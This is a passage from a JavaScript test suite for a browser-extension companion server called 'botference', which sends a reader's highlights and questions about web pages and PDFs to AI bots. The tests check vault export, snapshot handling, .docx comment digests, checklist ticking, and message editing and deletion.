      // with each highlight above it; quote_style 'url-card' closes each quote
      // with the page's URL; the rest of the thread follows the quote
      'A neat point.',
      '',
      '> Quote one goes here.',
      '>',
      `> ${url}`,
      '',
      '@claude is this right?',
      '',
      '> Quote two — with an em dash.',
      '>',
      `> ${url}`,
      '',
      // agent_style 'callout', the default: an agent's words in a callout of
      // their own, kept apart from the quote above it by an empty comment
      '<!-- -->',
      '',
      '> [!note] Claude',
      '> MOCK claude reply.',
      '',
      '## Page chat',
      '',
      '@claude what is this about?',
      '',
      '> [!note] Claude',
      '> MOCK claude reply.',
      '',
    ].join('\n');
    assert.equal(r.json.path, path.join(vault, 'Web Clippings', 'Export Fixture.md'));
    assert.equal(fs.readFileSync(r.json.path, 'utf8'), expected);
    assert.equal(r.json.mode, 'all', 'no mode asked for is the export as it always was');
    expectedAll = expected;
  });

  await test('POST /export {mode:"comments"} writes the reading without the conversation', async () => {
    const url = 'https://example.test/export-fixture';
    const r = await POST(base, '/export', { url, mode: 'comments' });
    assert.equal(r.json.ok, true);
    assert.equal(r.json.mode, 'comments');
    // the same note, replaced in place: one note per page, whichever mode
    // wrote it last
    assert.equal(r.json.path, path.join(vault, 'Web Clippings', 'Export Fixture.md'));
    const note = fs.readFileSync(r.json.path, 'utf8');
    assert.equal(note, [
      '---',
      `url: ${url}`,
      'site: example.test',
      `saved: ${new Date().toISOString().slice(0, 10)}`,
      'tags: [botference-discuss]',
      '---',
      '',
      '# Export Fixture',
      '',
      // the defaults (comment-first, url-card); the question to a bot is not
      // part of the reading, so nothing goes above the second quote
      'A neat point.',
      '',
      '> Quote one goes here.',
      '>',
      `> ${url}`,
      '',
      '> Quote two — with an em dash.',
      '>',
      `> ${url}`,
      '',
    ].join('\n'));
    assert.ok(!note.includes('MOCK claude reply.'), 'no bot answers');
    assert.ok(!note.includes('@claude is this right?'), 'no questions put to a bot');
    assert.ok(!note.includes('## Page chat'), 'and no page chat at all');
    assert.ok(note.includes('> Quote two — with an em dash.'),
      'but the highlight survives a thread whose messages all filtered away');
    // …and asking again for everything puts it all back
    const back = await POST(base, '/export', { url, mode: 'all' });
    assert.equal(back.json.mode, 'all');
    assert.equal(fs.readFileSync(back.json.path, 'utf8'), expectedAll);
    // an unrecognised mode is not an error: it is everything, as before
    const odd = await POST(base, '/export', { url, mode: 'whatever' });
    assert.equal(odd.json.mode, 'all');
  });

  await test('re-export overwrites in place; a different url gets " (2)"', async () => {
    const url = 'https://example.test/export-fixture';
    const again = await POST(base, '/export', { url });
    assert.equal(again.json.path, path.join(vault, 'Web Clippings', 'Export Fixture.md'));
    const other = 'https://other.test/same-headline';
    await POST(base, '/page', { url: other, title: 'Export Fixture', site: 'other.test' });
    const r = await POST(base, '/export', { url: other });
    assert.equal(r.json.path, path.join(vault, 'Web Clippings', 'Export Fixture (2).md'));
    assert.deepEqual(fs.readdirSync(path.join(vault, 'Web Clippings')).filter(f => f.startsWith('Export Fixture')).sort(),
      ['Export Fixture (2).md', 'Export Fixture.md']);
  });

  // --- the reading log: a PDF export also logs the paper -------------------
  await test('POST /export logs a PDF in the vault\'s reading log, and only a PDF', async () => {
    const logPath = path.join(vault, 'Clippings', 'read-links.md');
    // no log in the vault: the export works as it always did, and none is made
    const url = 'https://papers.test/scaling-laws.pdf';
    await POST(base, '/page', { url, title: 'Scaling Laws', site: 'papers.test', kind: 'pdf' });
    await POST(base, '/thread', { url, quote: 'loss falls as a power law', prefix: 'the ', suffix: ' in',
      msg: { text: 'The whole paper in one line.' } });
    const none = await POST(base, '/export', { url, mode: 'comments' });
    assert.equal(none.json.ok, true);
    assert.equal(none.json.logged, false);
    assert.equal(none.json.log, logPath);
    assert.ok(!fs.existsSync(logPath), 'a vault without a log is not given one');

    const head = '| Date       | Published  | Article                      | Words | My comments | Tag      |\n'
      + '| ---------- | ---------- | ---------------------------- | ----- | ----------- | -------- |\n'
      + '| 2026-11-01 | 2026-10-31 | [An Essay](https://e.test/a) | 2865  | Good.       | #culture |\n';
    fs.mkdirSync(path.dirname(logPath), { recursive: true });
    fs.writeFileSync(logPath, head);
    const today = (d => [d.getFullYear(), String(d.getMonth() + 1).padStart(2, '0'),
      String(d.getDate()).padStart(2, '0')].join('-'))(new Date());

    // what the extension measured rides the body
    const r = await POST(base, '/export', { url, mode: 'comments', words: 8123, published: '2020-01-23' });
    assert.equal(r.json.logged, true);
    assert.equal(r.json.path, path.join(vault, 'Web Clippings', 'Scaling Laws.md'));
    let lines = fs.readFileSync(logPath, 'utf8').split('\n');
    assert.ok(lines[0].endsWith('| Tag      | Note |'), lines[0]);
    assert.ok(lines[1].endsWith('| -------- | --- |'), lines[1]);
    assert.equal(lines[2], head.split('\n')[2], 'the rows already there are untouched');
    assert.equal(lines[3],
      `| ${today} | 2020-01-23 | [Scaling Laws](${url}) | 8123 | | papers | [[Scaling Laws]] |`);

    // an older extension sends neither: the snapshot's words answer, and the
    // paper's row is updated in place rather than doubled
    await POST(base, '/snapshot', { url,
      html: '<section><h2>Page 1</h2><p>Scaling Laws for Neural Language Models<br>We study loss.</p></section>' });
    const again = await POST(base, '/export', { url, mode: 'comments' });
    assert.equal(again.json.logged, true);
    lines = fs.readFileSync(logPath, 'utf8').split('\n');
    assert.equal(lines.filter(l => l.includes('[Scaling Laws]')).length, 1, 'one row per paper');
    assert.equal(lines[3],
      `| ${today} | 2020-01-23 | [Scaling Laws](${url}) | 9    | | papers | [[Scaling Laws]] |`);

    // an article is the Web Clipper's job
    const before = fs.readFileSync(logPath, 'utf8');
    const art = await POST(base, '/export', { url: 'https://example.test/export-fixture', words: 10 });
    assert.equal(art.json.ok, true);
    assert.equal(art.json.logged, false);
    assert.equal(art.json.log, '');
    assert.equal(fs.readFileSync(logPath, 'utf8'), before, 'an article export leaves the log alone');
    fs.rmSync(path.dirname(logPath), { recursive: true, force: true });
  });

  // --- page text that moves under the reader -----------------------------
  await test('a later turn re-sends the page text only when the extension says it changed', async () => {
    const url = 'https://ledger.test/2026/living-draft';
    await POST(base, '/page', { url, title: 'Living Draft', site: 'ledger.test' });
    // the envelope of the next turn to reach the bridge, whatever control
    // steps precede it
    const nextTurn = async from => waitFor(
      () => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the user turn');

    // first turn: article_changed is set, but a brand-new chat gets the
    // ordinary page-context block — there is no "earlier" to differ from
    let from = inputs(logFile).length;
    await POST(base, '/thread', {
      url, quote: 'the draft as it stood', prefix: '', suffix: '',
      msg: { text: '@claude first look' }, article_text: ARTICLE, article_changed: true,
    });
    const first = await nextTurn(from);
    assert.ok(first.includes(`[web page: "Living Draft" · ${url}]`), 'first-turn context');
    assert.ok(first.includes(ARTICLE));
    assert.ok(!first.includes('has been updated'), 'no refresh banner on turn one');
    await waitFor(async () => (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json.session_id,
      'sid capture on the living draft');

    // later turn, text moved: the refreshed article rides again, flagged
    from = inputs(logFile).length;
    await POST(base, '/reply', {
      url, thread_id: '__page__', text: '@claude and now?',
      article_text: ARTICLE2, article_changed: true,
    });
    const later = await nextTurn(from);
    assert.ok(later.startsWith('@claude [the page content has been updated since earlier in this chat]\n'),
      'the refresh banner leads the envelope');
    assert.ok(later.includes(ARTICLE2), 'with the new text');
    assert.ok(!later.includes(`[web page: "Living Draft"`), 'and not the first-turn header');

    // later turn, text unchanged: no context at all, however much the
    // extension sent along
    from = inputs(logFile).length;
    await POST(base, '/reply', {
      url, thread_id: '__page__', text: '@claude quietly', article_text: ARTICLE2,
    });
    const quiet = await nextTurn(from);
    assert.ok(!quiet.includes('has been updated'), 'unflagged text is not resent');
    assert.ok(!quiet.includes(ARTICLE2));
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.ok(!JSON.stringify(page).includes('REWRITTEN'), 'page text is never persisted');
  });

  // --- the snapshot names the whole document ------------------------------
  // The inline slice is orientation, not the document: where a page's snapshot
  // is on disk, the envelope names its ABSOLUTE path and the bot reads the
  // file — the library's route, which works because reads are pre-allowed and
  // the companion's deny-all permission gate only ever sees writes. On a
  // 15-page PDF the inline slice is pages 1-2; the file is the whole paper.
  await test('a snapshot-backed page names the snapshot file, caps the slice, and says the page', async () => {
    const url = 'https://arxiv.test/abs/2608.01234';
    await POST(base, '/page', { url, title: 'Fifteen Pages of Proof', site: 'arxiv.test' });
    // a PDF-shaped snapshot: one <section> per page, as the viewer posts them
    const sections = Array.from({ length: 15 }, (_, i) =>
      `<section><h2>Page ${i + 1}</h2><p>page ${i + 1} body: ${'lemma '.repeat(40)}</p></section>`).join('');
    const snap = await POST(base, '/snapshot', { url, html: sections });
    assert.equal(snap.json.stored, true);
    const key = crypto.createHash('sha1').update(url).digest('hex');
    const snapFile = path.join(root, '.botference', 'plugin', 'snapshots', `${key}.html`);
    assert.ok(fs.existsSync(snapFile), 'the snapshot really is on disk');

    // ~4000 chars of page-marked text: under the old 6000 cap, over the 2500
    // the envelope keeps once the file carries the rest
    const longText = Array.from({ length: 15 }, (_, i) =>
      `[page ${i + 1}] page ${i + 1} body: ${'lemma '.repeat(40)}`).join('\n');
    const from = inputs(logFile).length;
    const r = await POST(base, '/thread', {
      url, quote: 'page 14 body', prefix: '', suffix: '', page: 14,
      msg: { text: '@claude is the induction on page 14 sound?' }, article_text: longText,
    });
    assert.equal(r.json.queued, true);
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(turn.includes(`The full text of this page is on this machine, at ${snapFile}`),
      'the snapshot is named by absolute path');
    assert.ok(turn.includes('one <section> per page, each headed "Page N"'),
      'and the file\'s shape is described');
    assert.ok(turn.includes('[page 1]'), 'the inline slice still opens the document');
    assert.ok(!turn.includes('[page 15]'), 'but it is a slice — the FILE is the document');
    assert.ok(turn.includes('This comment is on page 14 of the document.'),
      'the turn says which page the comment sits on');
    assert.ok(turn.includes(`[web page: "Fifteen Pages of Proof" · ${url}]`),
      'the first-turn header is unchanged');
  });

  await test('the snapshot path rides every turn, not just the first', async () => {
    const url = 'https://arxiv.test/abs/2608.01234';
    const key = crypto.createHash('sha1').update(url).digest('hex');
    const snapFile = path.join(root, '.botference', 'plugin', 'snapshots', `${key}.html`);
    // wait out the sid capture so the next turn is a /resume, i.e. not first
    await waitFor(async () => (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json.session_id,
      'sid capture on the snapshot page');
    const from = inputs(logFile).length;
    await POST(base, '/reply', { url, thread_id: '__page__', text: '@claude and the conclusion?' });
    const later = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the later turn');
    assert.ok(later.includes(snapFile),
      'the path is repeated — a turn is all a resumed session is guaranteed to carry');
    assert.ok(!later.includes('[web page:'), 'without re-sending the first-turn context');
    assert.ok(!later.includes('This comment is on page'), 'page chat sits on no page');
  });

  await test('no snapshot on disk: the inline envelope, uncut, and never an error', async () => {
    const url = 'https://ledger.test/2026/no-snapshot';
    await POST(base, '/page', { url, title: 'No Snapshot', site: 'ledger.test' });
    // over the snapshot slice (2500), under ARTICLE_MAX (6000): all of it rides
    const inline = `${ARTICLE} ${'margin note. '.repeat(300)}THE-VERY-END`;
    assert.ok(inline.length > 2500 && inline.length < 6000, 'the fixture sits between the two caps');
    const from = inputs(logFile).length;
    const r = await POST(base, '/thread', {
      url, quote: 'plain passage', prefix: '', suffix: '', page: 3,
      msg: { text: '@claude a plain question' }, article_text: inline,
    });
    assert.equal(r.json.queued, true);
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(turn.includes('THE-VERY-END'), 'the whole inline text rides, to the old cap');
    assert.ok(!turn.includes('full text of this page is on this machine'), 'no snapshot, no path line');
    assert.ok(turn.includes('This comment is on page 3 of the document.'),
      'the locality line needs no snapshot — the thread knows its page');
  });

  // A struck passage is a suggested deletion the reader drew on the document,
  // and the turn has to carry it BOTH ways: the bot is told, and the bot is
  // told not to act. Half of this — the telling — is the easy half; the other
  // half is why the wording is asserted rather than merely its presence.
  await test('a struck passage rides the envelope as context, with the hands-off instruction', async () => {
    const url = 'https://arxiv.test/abs/2608.09999';
    await POST(base, '/page', { url, title: 'Struck Proof', site: 'arxiv.test', kind: 'pdf' });
    const from = inputs(logFile).length;
    const r = await POST(base, '/thread', {
      url, quote: 'the induction is trivial', prefix: '', suffix: '', page: 7, mark: 'strike',
      msg: { text: '@claude why did I want this gone?' },
    });
    assert.equal(r.json.queued, true);
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(/has STRUCK this passage through/.test(turn), 'the turn says the passage is struck');
    assert.ok(/suggested deletion/.test(turn), '…and what a strike means');
    assert.ok(/background, not an instruction/.test(turn), '…and that it is context, not a request');
    assert.ok(/do not carry out, argue for, or offer to make the deletion unless they ask/.test(turn),
      '…in the words that stop a helpful model from doing it anyway');
    assert.ok(turn.includes('This comment is on page 7 of the document.'),
      'the page line it rides beside is untouched');
  });

  await test('an ordinary highlight says nothing about strikes', async () => {
    const url = 'https://arxiv.test/abs/2608.09998';
    await POST(base, '/page', { url, title: 'Plain Proof', site: 'arxiv.test', kind: 'pdf' });
    const from = inputs(logFile).length;
    await POST(base, '/thread', {
      url, quote: 'the induction is trivial', prefix: '', suffix: '', page: 7,
      msg: { text: '@claude is this sound?' },
    });
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(!/STRUCK/.test(turn), 'no strike, no line — the envelope is the one it always was');
  });

  // --- lazy persistence meets the envelope --------------------------------
  // Under "No record until the reader acts" the extension holds every write
  // until the first act, then lands them in one fixed order — record,
  // snapshot, message — so the turn that first act summons is planned against
  // a page whose full text is already on disk. This is that wire sequence,
  // replayed, ending in the assertion the ordering exists FOR.
  await test('the first-ever message: record and snapshot land first, and the turn reads the file', async () => {
    const url = 'https://ledger.test/2026/first-act';
    const k = crypto.createHash('sha1').update(url).digest('hex');
    assert.ok(!fs.existsSync(path.join(root, '.botference', 'plugin', 'pages', `${k}.json`)),
      'no record exists before the act');
    await POST(base, '/page', { url, title: 'First Act', site: 'ledger.test' });
    const snap = await POST(base, '/snapshot', { url, html: '<p>the whole reading, kept for the bots</p>' });
    assert.equal(snap.json.stored, true, 'the snapshot lands before the message');
    const from = inputs(logFile).length;
    const r = await POST(base, '/thread', {
      url, quote: 'the whole reading', prefix: '', suffix: '',
      msg: { text: '@claude the first-ever message on this page' },
    });
    assert.equal(r.json.queued, true);
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    const snapFile = path.join(root, '.botference', 'plugin', 'snapshots', `${k}.html`);
    assert.ok(turn.includes(snapFile),
      'the very first turn on the page already names the snapshot by absolute path');
  });

  // --- re-capture: a later snapshot replaces the earlier one ---------------
  // A paywalled or late-filled article is captured at load as a headline and
  // a stub; the prose lands seconds later and the extension sends the page
  // again. The file the bots are told to read must be the NEWER one.
  await test('a second /snapshot for the same page replaces the first', async () => {
    const url = 'https://ledger.test/2026/late-hydrated';
    const k = crypto.createHash('sha1').update(url).digest('hex');
    const snapFile = path.join(root, '.botference', 'plugin', 'snapshots', `${k}.html`);
    await POST(base, '/page', { url, title: 'Late Hydrated', site: 'ledger.test' });
    const first = await POST(base, '/snapshot', { url, html: '<h1>Late Hydrated</h1><p>HEADER-ONLY stub.</p>' });
    assert.equal(first.json.stored, true);
    assert.ok(fs.readFileSync(snapFile, 'utf8').includes('HEADER-ONLY'));
    const second = await POST(base, '/snapshot', { url,
      html: '<h1>Late Hydrated</h1><p>The FULL-BODY paragraph that arrived after the paywall check.</p>' });
    assert.equal(second.json.stored, true, 'the second capture is stored too');
    const now = fs.readFileSync(snapFile, 'utf8');
    assert.ok(now.includes('FULL-BODY'), 'the file is the newer capture');
    assert.ok(!now.includes('HEADER-ONLY'), '…and nothing of the stale one is left');
    const from = inputs(logFile).length;
    await POST(base, '/thread', { url, quote: 'FULL-BODY paragraph', prefix: '', suffix: '',
      msg: { text: '@claude what does the body say?' } });
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(turn.includes(snapFile), 'and the turn points the bots at that file');
  });

  // --- .docx comments ----------------------------------------------------
  await test('a .docx rides a mention and its comments reach the envelope', async () => {
    const url = 'https://docs.google.test/document/d/abc/edit';
    await POST(base, '/page', { url, title: 'Reviewed Doc', site: 'docs.google.test' });
    const from = inputs(logFile).length;
    const r = await POST(base, '/reply', {
      url, thread_id: '__page__', text: '@claude what are people objecting to?',
      docx_b64: docxB64(),
    });
    assert.equal(r.json.queued, true);
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(turn.includes('\n[comments on this document]\n'), 'the digest is appended');
    assert.ok(turn.includes('Priya Raman: The load-factor claim needs a source.'),
      'runs inside one comment are joined');
    assert.ok(turn.includes('Tom & Co: Agreed & noted. Second paragraph of the same comment.'),
      'entities decoded, paragraphs flattened');
    assert.ok(!turn.includes('Empty:'), 'a comment with no words is dropped');
    assert.ok(!turn.includes('<w:'), 'no xml survives');
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.ok(!JSON.stringify(page).includes('Priya'), 'the document is never persisted');
  });

  await test('a corrupted .docx is ignored, not fatal', async () => {
    const url = 'https://docs.google.test/document/d/broken/edit';
    await POST(base, '/page', { url, title: 'Broken Doc', site: 'docs.google.test' });
    const from = inputs(logFile).length;
    const r = await POST(base, '/reply', {
      url, thread_id: '__page__', text: '@claude read this',
      docx_b64: Buffer.from('PK truncated upload, no directory here').toString('base64'),
    });
    assert.equal(r.json.queued, true, 'the comment is still sent');
    const turn = await waitFor(() => inputs(logFile).slice(from).find(t => t.startsWith('@claude ')), 'the turn');
    assert.ok(!turn.includes('[comments on this document]'), 'no digest, no crash');
  });

  await test('a .docx over 8MB is refused before anything is saved', async () => {
    const url = 'https://docs.google.test/document/d/huge/edit';
    await POST(base, '/page', { url, title: 'Huge Doc', site: 'docs.google.test' });
    const r = await POST(base, '/reply', {
      url, thread_id: '__page__', text: '@claude have a look',
      docx_b64: Buffer.alloc(8 * 1024 * 1024 + 1024).toString('base64'),
    });
    assert.equal(r.status, 413);
    assert.equal(r.json.ok, false);
    const page = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json;
    assert.deepEqual(page.page_chat, [], 'a refused request leaves no message behind');
  });

  // --- ticking a checklist -----------------------------------------------
  const TICK_URL = 'https://ledger.test/2026/checklist';
  const TICK_TEXT = [
    'Three things worth doing:',
    '- [ ] check the load factor',
    '  * [ ] find a source for the 2019 figure',
    '1. [ ] email the operator',
    '',
    'Note: - [ ] mid-line boxes are prose, not items.',
  ].join('\n');
  let tickTs = '';
  await test('POST /tick toggles a bot checklist in every marker style', async () => {
    process.env.BOTFERENCE_PROJECT_ROOT = root;
    const store = await import('../store.mjs');
    const page = store.blankPage({ url: TICK_URL, title: 'Checklist', site: 'ledger.test' });
    tickTs = new Date().toISOString();
    // authored by a BOT: ticking someone else's checklist is the whole point
    page.page_chat = [{ author: 'claude', ts: tickTs, text: TICK_TEXT }];
    store.savePage(page);

    const tick = (index, checked) => POST(base, '/tick',
      { url: TICK_URL, thread_id: '__page__', ts: tickTs, index, checked });
    // the expected text, byte-for-byte, with the given LINES ticked
    const marked = (...lines) => TICK_TEXT.split('\n')
      .map((l, n) => (lines.includes(n) ? l.replace('[ ]', '[x]') : l)).join('\n');

    const a = await tick(0, true);
    assert.equal(a.json.ok, true);
    assert.equal(a.json.text, marked(1), 'the dash item, and nothing else');
    assert.equal((await tick(1, true)).json.text, marked(1, 2), 'the indented star item');
    const c = await tick(2, true);
    assert.equal(c.json.text, marked(1, 2, 3), 'the numbered item');
    assert.ok(c.json.text.includes('Note: - [ ] mid-line boxes are prose'),
      'a mid-line box is not a list item and is left alone');
    const back = await tick(0, false);
    assert.equal(back.json.text, marked(2, 3), 'and it unticks');
    const stored = (await GET(base, `/page?url=${encodeURIComponent(TICK_URL)}`)).json;
    assert.equal(stored.page_chat[0].text, back.json.text, 'the ticked text is on disk');
    assert.equal(stored.page_chat[0].author, 'claude', 'and it is still the bot\'s message');
  });

  await test('POST /tick refuses an unknown message and an index off the end', async () => {
    const bad = [
      [{ url: TICK_URL, thread_id: '__page__', ts: 'not-a-ts', index: 0, checked: true }, 404],
      [{ url: TICK_URL, thread_id: 't-nope', ts: tickTs, index: 0, checked: true }, 404],
      [{ url: 'https://ledger.test/2026/never-seen', ts: tickTs, index: 0, checked: true }, 404],
      [{ url: TICK_URL, thread_id: '__page__', ts: tickTs, index: 3, checked: true }, 400],
      [{ url: TICK_URL, thread_id: '__page__', ts: tickTs, index: -1, checked: true }, 400],
      [{ url: TICK_URL, thread_id: '__page__', ts: tickTs, checked: true }, 400],
    ];
    for (const [body, status] of bad) {
      const r = await POST(base, '/tick', body);
      assert.equal(r.status, status, JSON.stringify(body));
      assert.equal(r.json.ok, false);
    }
  });

  await test('POST /tick works in an anchored thread and broadcasts the page', async () => {
    const url = 'https://ledger.test/2026/thread-checklist';
    const t = (await POST(base, '/thread', {
      url, quote: 'a passage', prefix: '', suffix: '', msg: { text: 'plan:\n- [ ] one\n- [ ] two' },
    })).json.thread;
    const before = stream.events.length;
    const r = await POST(base, '/tick',
      { url, thread_id: t.id, ts: t.msgs[0].ts, index: 1, checked: true });
    assert.equal(r.json.text, 'plan:\n- [ ] one\n- [x] two');
    await waitFor(() => stream.events.slice(before).some(e => e.type === 'page' && e.url === url),
      'page invalidation after a tick');
  });

  // --- addressing a message: ts + discriminators --------------------------
  // The companion stamps whole milliseconds, so a timestamp names a message
  // only by luck. These build the collisions that really happen — a bot's
  // tools summary beside its answer, two bots answering in the same tick —
  // straight into the record, and check that a save, a tick or a delete lands
  // where the reader pointed.
  const sameMs = async (url, msgs) => {
    process.env.BOTFERENCE_PROJECT_ROOT = root;
    const store = await import('../store.mjs');
    const page = store.blankPage({ url, title: 'Same Millisecond', site: 'ledger.test' });
    page.page_chat = msgs;
    store.savePage(page);
    return page;
  };
  const chatOf = async url =>
    (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json.page_chat;

  await test('a typed /fresh @claude is a command to the bridge, not a message to the bots', async () => {
    const url = 'https://ledger.test/2026/typed-fresh';
    await sameMs(url, []);
    const before = inputs(logFile).length;
    const r = await POST(base, '/reply', { url, thread_id: '__page__', text: '/fresh @claude' });
    assert.equal(r.json.control, '/fresh @claude');
    await waitFor(() => inputs(logFile).length > before, 'the control turn reached the bridge');
    const sent = inputs(logFile).slice(before);
    assert.deepEqual(sent, ['/fresh @claude'], 'bare command, no envelope');
    const chat = (await GET(base, `/page?url=${encodeURIComponent(url)}`)).json.page_chat;
    assert.equal(chat[0].text, '/fresh @claude');
    assert.equal(chat[1].author, 'botference');
    assert.match(chat[1].text, /clean memory/);
    assert.ok(!chat.some(m => m.author === 'claude'), 'no bot was asked anything');
  });

  await test('editing your message RESENDS it: later replies are set aside, the new text goes out', async () => {
    const me = (await GET(base, '/whoami')).json.handle;
    const url = 'https://ledger.test/2026/edit-resends';
    const t0 = new Date(Date.now() - 5000).toISOString();
    const t1 = new Date(Date.now() - 4000).toISOString();
    await sameMs(url, [
      { author: me, ts: t0, text: '@claude first version of my question', route: '@claude ' },
      { author: 'claude', ts: t1, text: 'an answer to the first version' },
    ]);
    const before = inputs(logFile).length;
    const r = await POST(base, '/edit', { url, thread_id: '__page__', ts: t0, author: me,
      text: '@claude second version, much longer and clearer' });
    assert.equal(r.json.resent, true, 'the edit was resent');
    assert.equal(r.json.set_aside, 1, 'the old answer was set aside');
    await waitFor(() => inputs(logFile).length > before, 'a new turn went to the bridge');
    const sent = inputs(logFile).slice(before).join('\n');
    assert.ok(/second version, much longer/.test(sent), 'the new text went out');
    assert.ok(/EDITED this message/.test(sent), 'the bots are told it is an edit');
    const chat = await chatOf(url);
    const old = chat.find(m => m.ts === t1);
    assert.equal(old.superseded, t0, 'the set-aside answer points at the edit');
    const mine = chat.find(m => m.ts === t0);
    assert.equal(mine.text, '@claude second version, much longer and clearer');
    assert.ok(mine.edited, 'the edited message is stamped');
    // a save that changes nothing is a plain rewrite, not a resend
    const same = await POST(base, '/edit', { url, thread_id: '__page__', ts: t0, author: me,
      text: '@claude second version, much longer and clearer' });
    assert.ok(!same.json.resent);
  });

  await test('a tools summary and the answer share a ts: /edit and /tick take the answer', async () => {
    const me = (await GET(base, '/whoami')).json.handle;
    const url = 'https://ledger.test/2026/tools-collision';
    const ts = new Date().toISOString();
    await sameMs(url, [
      { author: me, ts, kind: 'tools', text: 'Explored · 2 steps\n- [ ] not this box' },
      { author: me, ts, text: 'the answer\n- [ ] the real box' },
    ]);
    const ticked = await POST(base, '/tick',
      { url, thread_id: '__page__', ts, index: 0, checked: true, author: me });
    assert.equal(ticked.json.text, 'the answer\n- [x] the real box', 'the answer was ticked');
    assert.ok(!('ambiguous' in ticked.json), 'the tools/answer split is not a tie');
    const edited = await POST(base, '/edit',
      { url, thread_id: '__page__', ts, text: 'revised answer', author: me, resend: false });
    assert.equal(edited.json.msg.text, 'revised answer');
    let chat = await chatOf(url);
    assert.equal(chat[0].text, 'Explored · 2 steps\n- [ ] not this box', 'the tools row is untouched');
    assert.equal(chat[1].text, 'revised answer');
    // and kind:"tools" is how you ask for the other one on purpose
    const onTools = await POST(base, '/edit',
      { url, thread_id: '__page__', ts, text: 'Explored · 3 steps', author: me, kind: 'tools', resend: false });
    assert.equal(onTools.json.msg.kind, 'tools');
    chat = await chatOf(url);
    assert.equal(chat[0].text, 'Explored · 3 steps');
    assert.equal(chat[1].text, 'revised answer', 'the answer stayed put');
  });

  await test('author steers between two authors stamped the same millisecond', async () => {
    const url = 'https://ledger.test/2026/two-bots-one-ms';
    const ts = new Date().toISOString();
    const fresh = () => sameMs(url, [
      { author: 'claude', ts, text: 'claude:\n- [ ] claude box' },
      { author: 'codex', ts, text: 'codex:\n- [ ] codex box' },
    ]);
    await fresh();
    const r = await POST(base, '/tick',
      { url, thread_id: '__page__', ts, index: 0, checked: true, author: 'codex' });
    assert.equal(r.json.text, 'codex:\n- [x] codex box');
    let chat = await chatOf(url);
    assert.equal(chat[0].text, 'claude:\n- [ ] claude box', 'the other bot was not touched');
    // an unknown name is no reason to refuse: the ts still names a message
    const stray = await POST(base, '/tick',
      { url, thread_id: '__page__', ts, index: 0, checked: true, author: 'gemini' });
    assert.equal(stray.status, 200);
    assert.equal(stray.json.ambiguous, true, 'nothing narrowed it, so say so');

    await fresh();
    await POST(base, '/delete', { url, thread_id: '__page__', ts, author: 'claude' });
    chat = await chatOf(url);
    assert.deepEqual(chat.map(m => m.author), ['codex'], 'the named message went, alone');
  });

  await test('an unbreakable tie resolves to the first message and says ambiguous', async () => {
    const url = 'https://ledger.test/2026/true-tie';
    const ts = new Date().toISOString();
    await sameMs(url, [
      { author: 'claude', ts, text: 'first:\n- [ ] a' },
      { author: 'claude', ts, text: 'second:\n- [ ] b' },
    ]);
    const r = await POST(base, '/tick',
      { url, thread_id: '__page__', ts, index: 0, checked: true, author: 'claude' });
    assert.equal(r.json.ambiguous, true, 'the client can warn instead of trusting it');
    assert.equal(r.json.text, 'first:\n- [x] a', 'and the first is the one that moved');
    const chat = await chatOf(url);
    assert.equal(chat[1].text, 'second:\n- [ ] b');
  });

  await test('a legacy payload with no author or kind behaves exactly as before', async () => {
    const me = (await GET(base, '/whoami')).json.handle;
    const url = 'https://ledger.test/2026/legacy-payload';
    const ts = new Date().toISOString();
    const other = new Date(Date.now() + 1000).toISOString();
    await sameMs(url, [
      { author: me, ts, text: 'mine\n- [ ] box' },
      { author: 'claude', ts: other, text: 'the bot\'s' },
    ]);
    const ticked = await POST(base, '/tick',
      { url, thread_id: '__page__', ts, index: 0, checked: true });
    assert.equal(ticked.json.text, 'mine\n- [x] box');
    assert.ok(!('ambiguous' in ticked.json), 'a unique ts is never ambiguous');
    const edited = await POST(base, '/edit', { url, thread_id: '__page__', ts, text: 'mine, revised' });
    assert.equal(edited.json.msg.text, 'mine, revised');
    assert.ok(!('ambiguous' in edited.json));
    // still the bots' words, still refused, with nothing on the wire but a ts
    const denied = await POST(base, '/edit', { url, thread_id: '__page__', ts: other, text: 'nope' });
    assert.equal(denied.status, 403);
    const gone = await POST(base, '/delete', { url, thread_id: '__page__', ts: other });
    assert.equal(gone.json.ok, true);
    assert.deepEqual((await chatOf(url)).map(m => m.text), ['mine, revised']);
  });

  await test('a same-ms bot answer is safe from the owner\'s own edit and delete', async () => {
    const me = (await GET(base, '/whoami')).json.handle;
    const url = 'https://ledger.test/2026/mine-and-theirs';
    const ts = new Date().toISOString();
    await sameMs(url, [
      { author: 'claude', ts, text: 'the bot answered' },
      { author: me, ts, text: 'and I typed at the same instant' },
    ]);
    // no author on the wire: /edit and /delete may only touch yours anyway, so
    // yours is the tie-breaker — this used to 403 on the bot's message
    const edited = await POST(base, '/edit', { url, thread_id: '__page__', ts, text: 'my words, revised' });
    assert.equal(edited.status, 200);
    assert.equal(edited.json.msg.author, me);
    // /delete is different: the owner may retract a bot's reply on purpose, so
    // there is no implicit "mine" — the row's author is what points it
    const mine = await POST(base, '/delete', { url, thread_id: '__page__', ts, author: me });
    assert.ok(!('ambiguous' in mine.json), 'the author settled it');
    assert.deepEqual((await chatOf(url)).map(m => m.author), ['claude'], 'the bot\'s answer survived');
    const theirs = await POST(base, '/delete', { url, thread_id: '__page__', ts, author: 'claude' });
    assert.equal(theirs.json.ok, true);
    assert.deepEqual(await chatOf(url), [], 'and the owner can still take the bot\'s away');
  });

  // --- file writing is off ------------------------------------------------
